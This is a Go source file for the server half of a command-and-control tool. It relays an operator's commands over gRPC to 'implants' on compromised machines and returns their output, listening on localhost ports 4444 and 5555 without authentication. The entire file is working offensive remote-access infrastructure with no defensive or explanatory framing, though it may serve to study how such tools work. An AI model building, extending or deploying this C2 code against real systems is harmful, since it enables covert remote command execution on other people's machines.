package main

import (
	"c2/api/proto/api"
	"context"
	"errors"
	"fmt"
	"log"
	"net"

	"google.golang.org/grpc"
)

type ImplantServer struct {
	api.UnimplementedImplantServer
	work, output chan *api.Command
}

type AdminServer struct {
	api.UnimplementedAdminServer
	work, output chan *api.Command
}

func NewImplantServer(work, output chan *api.Command) *ImplantServer {
	return &ImplantServer{
		work:   work,
		output: output,
	}
}

func NewAdminServer(work, output chan *api.Command) *AdminServer {
	return &AdminServer{
		work:   work,
		output: output,
	}
}

func (s *ImplantServer) FetchCommand(ctx context.Context, empty *api.Empty) (*api.Command, error) {
	cmd := new(api.Command)
	select {
	case cmd, ok := <-s.work:
		if ok {
			return cmd, nil
		}
		return nil, errors.New("channel closed")
	default:
		return cmd, nil
	}
}

func (s *ImplantServer) SendOutput(ctx context.Context, command *api.Command) (*api.Empty, error) {
	s.output <- command
	return &api.Empty{}, nil
}

func (s *AdminServer) RunCommand(ctx context.Context, cmd *api.Command) (*api.Command, error) {
	var res *api.Command

	go func() {
		s.work <- cmd
	}()

	res = <-s.output

	return res, nil
}

func main() {
	var (
		ImplantListener, AdminListener net.Listener
		err                            error
		opts                           []grpc.ServerOption
		work, output                   chan *api.Command
	)

	work, output = make(chan *api.Command), make(chan *api.Command)
	implant := NewImplantServer(work, output)
	admin := NewAdminServer(work, output)
	if ImplantListener, err = net.Listen("tcp", fmt.Sprintf("localhost:%d", 4444)); err != nil {
		log.Fatalf("Failed to listen: %v", err)
	}

	if AdminListener, err = net.Listen("tcp", fmt.Sprintf("localhost:%d", 5555)); err != nil {
		log.Fatalf("Failed to listen: %v", err)
	}

	grpcAdminServer, grpcImplantServer := grpc.NewServer(opts...), grpc.NewServer(opts...)
	api.RegisterImplantServer(grpcImplantServer, implant)
	api.RegisterAdminServer(grpcAdminServer, admin)
	go func() {
		grpcImplantServer.Serve(ImplantListener)
	}()
	grpcAdminServer.Serve(AdminListener)
}
